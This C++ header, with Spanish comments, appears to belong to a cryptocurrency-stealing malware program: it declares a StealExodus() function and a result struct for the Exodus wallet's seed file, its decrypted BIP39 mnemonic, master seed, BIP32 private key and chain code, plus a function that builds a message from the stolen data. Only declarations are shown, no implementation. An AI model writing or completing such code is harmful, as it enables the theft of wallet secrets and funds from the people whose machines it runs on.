#pragma once
#include <string>
#include <vector>

struct ExodusOut {
    bool found = false;      // existe %APPDATA%\Exodus\exodus.wallet\seed.seco
    bool unlocked = false;   // passphrase OK + SECO descifrado + mnemonic derivado
    std::string version;     // app-XX.Y.Z de %LOCALAPPDATA%\Exodus (o "")
    std::string mnemonic;    // BIP39 (solo si unlocked)
    std::string masterHex;   // master seed 64B hex (solo si unlocked)
    std::string privHex;     // BIP32 master priv 32B hex (solo si unlocked)
    std::string chainHex;    // BIP32 chain code 32B hex (solo si unlocked)
    std::string report;      // monedas, cuentas, ids de unsafe-storage
    std::string summary;
};

ExodusOut StealExodus();
std::string BuildExodusMsg(const ExodusOut& e);
